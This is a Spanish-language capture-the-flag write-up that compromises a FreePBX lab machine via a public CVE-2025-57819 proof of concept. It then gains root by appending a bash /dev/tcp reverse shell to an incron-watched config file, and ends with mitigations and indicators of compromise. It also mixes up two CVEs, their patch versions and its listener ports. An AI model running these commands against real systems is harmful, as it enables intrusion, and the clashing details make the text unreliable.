
### Footprinting
Vamos a empezar con un escaneo a los puertos

```bash
nmap -sV -sC -p- --min-rate 4000 -T4 10.129.235.142
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 7.4 (protocol 2.0)
80/tcp open http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
```

Viendo esto tenemos que agregar la web a /etc/hosts
```bash
echo "10.129.235.142 connected.htb" | sudo tee -a /etc/hosts
```

En el primer vistazo de la pagina veo que es un servicio llamado freePBX
[FreePBX](https://www.freepbx.org/) is **an open-source, web-based IP PBX management platform that sits on top of Asterisk to help you run and configure VoIP phone systems**. Maintained by Sangoma and a global community, it lets you set up extensions, call routing, menus, voicemail, and SIP trunks from a browser instead of editing raw configuration files by hand.

Con wappalyzer podemos ver las tecnologias que usa, guardamos lo interesante
Apache, PHP y CentOS

![](/connected/Pasted_image_20261212131128.png)

Solo funciona el panel de admin y solamente responde el panel de login
![](/connected/Pasted_image_20261212131533.png)

Encontramos la version de freePBX
![](/connected/Pasted_image_20261212131207.png)
Buscando algun CVE encuentro que es vulnerable a RCE 
>FreePBX **16.0.40** is the patched release for ==[CVE-2026-54710](https://www.cve.org/CVERecord?id=CVE-2026-54710)==, an authenticated remote code execution (RCE) vulnerability in the **Superfecta** module (CVSS 4.0 score: **8.6 High**). [[1](https://www.cve.org/CVERecord?id=CVE-2026-54710)]

Necesito investigar como es la cadena de ataque y me encuentro en esta pagina
https://www.penligent.ai/hackinglabs/freepbx-16-0-40-7-and-cve-2025-57819/

![](/connected/Pasted_image_20261212131940.png)

Buscamos algun repo en GitHub que tenga el PoC
https://github.com/ozcanpng/CVE-2025-57819-FreePBX-RCE2Root
Antes que nada ponemos un listener
```bash
nc -lvnp 1234
```
Luego clonamos el repo, instalamos los requisitos y explotamos
```bash
git clone https://github.com/ozcanpng/CVE-2025-57819-FreePBX-RCE2Root
cd CVE-2025-57819-FreePBX-RCE2Root

python -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

python3 CVE-2025-57819.py connected.htb <Mi_IP> 4444
```
![](/connected/Pasted_image_20261212132949.png)

Este script ya trae la escalada de privilegios. Pero voy a ver como se tendria que ser desde el usuario hasta root. 

Asumo que estoy como el usuario asterisk, solo tiene permisos de bajos privilegios pero ejecuta el software (FreePBX) que requiere automatización para tareas administrativas.

Asi que en vez de ver los mecanismos que ejecutan tareas automáticamente como `root` que seria  `cron`  e **`incron`** (basado en eventos del sistema de archivos). 
`incron` seria interesante porque, si monitorea un archivo que puedo escribir, en teoria podria ejecutarlo como root. 

Buscamos archivos que puedan ser escritos por asterisk 
```bash
find /etc -user asterisk 2>/dev/null
```

Y encontramos esto que es muy interesante 
**DAHDI (Digium Asterisk Hardware Device Interface)** es el componente de telefonía tradicional de Asterisk (el motor detrás de FreePBX), utilizado para conectar hardware físico como líneas analógicas o digitales. 
En FreePBX, las tareas de reinicio de DAHDI son bastante comunes, por lo que los administradores configuran mecanismos automatizados para monitorear y reiniciar este servicio
En este caso: `/etc/dahdi/init.conf`
![](/connected/Pasted_image_20261212133928.png)

Asi que ponemos un listener y modificamos el `inif.conf`

```bash
#En nuestra maquina
nc -lvnp 4445
# Y en la maquina vulnerada 
echo 'bash -c "bash -i >& /dev/tcp/<TU_IP>/4444 0>&1" &' >> /etc/dahdi/init.conf
```
Disparamos el trigger de incron 
```bash
echo "restart" > /var/spool/asterisk/sysadmin/dahdi_restart
```
Y tenemos root!
![](/connected/Pasted_image_20261212134653.png)

---

La vulnerabilidad **CVE-2025-57819** es una falla crítica en el módulo comercial "endpoint" de FreePBX (afecta a versiones 15, 16 y 17). Su causa raíz es la **falta de sanitización adecuada de los datos de entrada del usuario**, lo que permite a un atacante no autenticado ejecutar código arbitrario en el servidor, comprometiendo completamente el sistema

### Explotacion / Cadena de ataque

1. **Punto de entrada (SQL Injection)**: El parámetro `brand` en el endpoint `/admin/ajax.php` del módulo "endpoint" se pasa directamente a una consulta SQL sin ser filtrado. Un atacante puede inyectar sentencias SQL maliciosas para manipular la base de datos sin necesidad de autenticación.
2. **Ejecución de codigo (RCE vía Cron)**: Aprovechando la inyección SQL, el atacante inserta una tarea maliciosa en la tabla `cron_jobs` de la base de datos de FreePBX. El sistema ejecutará esta tarea programada (generalmente cada minuto), lo que permite al atacante escribir un webshell (como un archivo PHP) en el directorio web y obtener así ejecución remota de comandos como el usuario `asterisk`.    
3. **Escalada de privilegios (Root)**: Una vez dentro, el atacante busca configuraciones débiles en el sistema. En el caso, abusamos de una regla de `incron` que se ejecuta como `root` y que lee un archivo de configuración (`/etc/dahdi/init.conf`) que es escribible por el usuario `asterisk`, logrando así la escalada final de privilegios.
### Como mitigarla

Actualizar FreePBX 
- **FreePBX 15**: versión **15.0.66** o superior.
- **FreePBX 16**: versión **16.0.89** o superior.
- **FreePBX 17**: versión **17.0.3** o superior.
Para verificar la version del endpoint: 

```bash
fwconsole ma list | grep endpoint
```

**Nunca expongas el panel de administración de FreePBX directamente a Internet**. Restringe el acceso al puerto 80/443 (o al puerto personalizado de admin) únicamente a direcciones IP de confianza utilizando el módulo de Firewall de FreePBX o reglas de firewall perimetral.

**Monitoreo de Indicadores de Compromiso (IoC)**  
Si sospechas que tu sistema pudo haber sido atacado, busca las siguientes señales:

- Presencia inusual del archivo `/var/www/html/.clean.sh`. 
- Modificación o eliminación reciente del archivo `/etc/freepbx.conf`.
- Solicitudes `POST` sospechosas al archivo `modular.php` en los logs del servidor web.
- Usuarios desconocidos en la tabla `ampusers` de la base de datos (especialmente con prefijos aleatorios)

La razón por la que `/var/www/html/.clean.sh` es un Indicador de Compromiso (IoC) es porque **no es un archivo legítimo del sistema, sino el script malicioso utilizado para "limpiar rastros"  después de explotar con exito CVE-2025-57819**

--- 

Hack the planet!
